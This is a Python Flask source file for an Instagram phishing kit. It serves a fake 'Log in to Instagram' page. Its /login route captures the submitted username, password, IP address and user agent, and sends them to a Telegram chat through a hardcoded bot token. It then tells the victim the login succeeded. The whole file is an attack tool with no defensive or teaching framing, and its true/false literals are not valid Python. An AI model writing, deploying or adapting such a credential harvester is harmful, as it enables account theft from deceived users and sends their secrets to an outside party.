# bot.py
import logging
from flask import Flask, request, jsonify
import requests
import threading
import time
from datetime import datetime

app = Flask(__name__)
BOT_TOKEN = "8497989338:AAGGD382IHH2KwAayKX577sHyGZ7tfOnlmw"  # Replace with your bot token
CHAT_ID = "5766139177"     # Get from @userinfobot or set dynamically

logging.basicConfig(level=logging.INFO)

def send_telegram_message(message):
    """Send message to Telegram bot"""
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    data = {
        "chat_id": CHAT_ID,
        "text": message,
        "parse_mode": "HTML"
    }
    try:
        requests.post(url, data=data)
    except Exception as e:
        print(f"Telegram send error: {e}")

@app.route('/login', methods=['POST'])
def fake_login():
    """Capture Instagram credentials"""
    data = request.json
    
    username = data.get('username', '')
    password = data.get('password', '')
    ip = request.remote_addr
    user_agent = request.headers.get('User-Agent', '')
    
    if username and password:
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        message = f"""
🚨 <b>INSTAGRAM CREDENTIALS CAPTURED</b> 🚨

👤 <b>Username:</b> <code>{username}</code>
🔑 <b>Password:</b> <code>{password}</code>
🌐 <b>IP:</b> <code>{ip}</code>
📱 <b>User-Agent:</b> <code>{user_agent[:100]}...</code>
⏰ <b>Time:</b> <code>{timestamp}</code>
        """
        send_telegram_message(message)
        return jsonify({"success": true, "message": "Login successful!"})
    
    return jsonify({"success": false, "message": "Invalid credentials"}), 400

@app.route('/')
def index():
    return """
    <!DOCTYPE html>
    <html>
    <head>
        <title>Instagram</title>
        <link rel="stylesheet" href="/static/style.css">
        <meta name="viewport" content="width=device-width, initial-scale=1">
    </head>
    <body>
        <div class="container">
            <div class="phone">
                <img src="data:image/svg+xml;base64,PHN2ZyB3aWR0aD0iMzYwIiBoZWlnaHQ9Ijc2MCIgdmlld0JveD0iMCAwIDM2MCA3NjAiIGZpbGw9Im5vbmUiIHhtbG5zPSJodHRwOi8vd3d3LnczLm9yZy8yMDAwL3N2ZyI+CjxyZWN0IHdpZHRoPSIzNjAiIGhlaWdodD0iNzYwIiBmaWxsPSIjRkZGRkZGIiByeD0iMjQiLz4KPC9zdmc+" alt="Instagram Phone">
            </div>
            <div class="form-container">
                <div class="logo">
                    <svg viewBox="0 0 24 24" width="80">
                        <path fill="#E4405F" d="M12 2.163c3.204 0 3.584.012 4.85.07 3.252.148 4.771 1.691 4.919 4.919.058 1.265.069 1.645.069 4.849 0 3.205-.012 3.584-.069 4.849-.149 3.225-1.664 4.771-4.919 4.919-1.266.058-1.644.07-4.85.07-3.204 0-3.584-.012-4.849-.07-3.26-.149-4.771-1.699-4.919-4.92-.058-1.265-.07-1.644-.07-4.849 0-3.204.013-3.583.07-4.849.149-3.227 1.664-4.771 4.919-4.919 1.266-.057 1.645-.069 4.849-.069zm0-2.163c-3.259 0-3.667.014-4.947.072-4.358.2-6.78 2.618-6.98 6.98-.059 1.281-.073 1.689-.073 4.948 0 3.259.014 3.668.072 4.948.2 4.358 2.618 6.78 6.98 6.98 1.281.058 1.689.072 4.948.072 3.259 0 3.668-.014 4.948-.072 4.354-.2 6.782-2.618 6.979-6.98.059-1.28.073-1.689.073-4.948 0-3.259-.014-3.667-.072-4.947-.196-4.354-2.617-6.78-6.979-6.98-1.281-.059-1.69-.073-4.949-.073zm0 5.838c-3.403 0-6.162 2.759-6.162 6.162s2.759 6.163 6.162 6.163 6.162-2.759 6.162-6.163c0-3.403-2.759-6.162-6.162-6.162zm0 10.162c-2.209 0-4-1.79-4-4 0-2.209 1.791-4 4-4s4 1.791 4 4c0 2.21-1.791 4-4 4zm6.406-11.845c-.796 0-1.441.645-1.441 1.44s.645 1.44 1.441 1.44c.795 0 1.439-.645 1.439-1.44s-.644-1.44-1.439-1.44z"/>
                    </svg>
                </div>
                <h1>Log in to Instagram</h1>
                <form id="loginForm">
                    <input type="text" id="username" placeholder="Phone number, username, or email" required>
                    <input type="password" id="password" placeholder="Password" required>
                    <button type="submit">Log in</button>
                </form>
                <div class="forgot">Forgot password?</div>
            </div>
        </div>
        <script src="/static/script.js"></script>
    </body>
    </html>
    """

if __name__ == '__main__':
    # Start Telegram polling in background (optional for dynamic chat detection)
    app.run(host='0.0.0.0', port=5000, debug=False)